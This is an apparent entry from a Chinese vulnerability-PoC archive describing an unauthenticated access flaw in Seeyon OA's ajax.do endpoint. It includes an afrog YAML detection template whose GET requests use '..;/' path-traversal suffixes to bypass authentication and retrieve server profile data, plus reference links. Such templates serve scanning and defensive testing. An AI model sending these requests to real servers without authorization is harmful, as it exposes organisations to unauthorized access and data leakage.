---
title: 'seeyon-ajax-unauthorized-access: seeyon ajax 未经授权访问'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: seeyon ajax
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-ajax-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/Vi5cwQZM-t-3ZxhVG_-smjoYN_l05leZuLW76BcEaSc_WHl9ogpMmG_eZ6z6DRNS0O4wR1lFS3NqCS0bpWLKBopPSFDt0s1lgdPmDQbP8NjmcdI
references:
- https://0xkami.top/2021/01/13/seeyonOA-ajax%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E5%8F%8A%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://forum.90sec.com/t/topic/1514
- https://github.com/YinWC/2021hvv_vul/blob/master/0408/%E8%87%B4%E8%BF%9COA%20ajax.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://developer.aliyun.com/article/1260379
- https://www.anquanke.com/post/id/230054
- https://www.cnblogs.com/pursue-security/p/17677105.html
- https://github.com/en0th/Seeyon-ajax-poc
- https://github.com/chaitin/xray/issues/1568
---

# seeyon-ajax-unauthorized-access: seeyon ajax 未经授权访问

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vi5cwQZM-t-3ZxhVG_-smjoYN_l05leZuLW76BcEaSc_WHl9ogpMmG_eZ6z6DRNS0O4wR1lFS3NqCS0bpWLKBopPSFDt0s1lgdPmDQbP8NjmcdI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seeyon ajax
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

seeyon ajax 未经授权访问

## PoC

```yaml
id: seeyon-ajax-unauthorized-access

info:
  name: seeyon ajax 未经授权访问
  author: x1n9Qi8
  severity: critical
  description: seeyon ajax 未经授权访问
  reference:
    - https://mp.weixin.qq.com/s/bHKDSF7HWsAgQi9rTagBQA
    - https://buaq.net/go-53721.html

rules:
    r0:
        request:
            method: GET
            path: /seeyon/thirdpartyController.do.css/..;/ajax.do
        expression: response.status == 200 && response.body.bcontains(bytes("java.lang.NullPointerException:null"))
    r1:
        request:
            method: GET
            path: /seeyon/personalBind.do.jpg/..;/ajax.do?method=ajaxAction&managerName=mMOneProfileManager&managerMethod=getOAProfile
        expression: response.status == 200 && response.body.bcontains(bytes("MMOneProfile")) && response.body.bcontains(bytes("productTags")) && response.body.bcontains(bytes("serverIdentifier")) && response.content_type.contains("application/json")
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_seeyon-ajax-unauthorized-access-seeyon-ajax-未经授权访问.yaml`](../../pocs/2025/2025_seeyon-ajax-unauthorized-access-seeyon-ajax-未经授权访问.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-ajax-unauthorized-access.yaml
- https://0xkami.top/2021/01/13/seeyonOA-ajax%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E5%8F%8A%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://forum.90sec.com/t/topic/1514
- https://github.com/YinWC/2021hvv_vul/blob/master/0408/%E8%87%B4%E8%BF%9COA%20ajax.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://developer.aliyun.com/article/1260379
- https://www.anquanke.com/post/id/230054
- https://www.cnblogs.com/pursue-security/p/17677105.html
- https://github.com/en0th/Seeyon-ajax-poc
- https://github.com/chaitin/xray/issues/1568
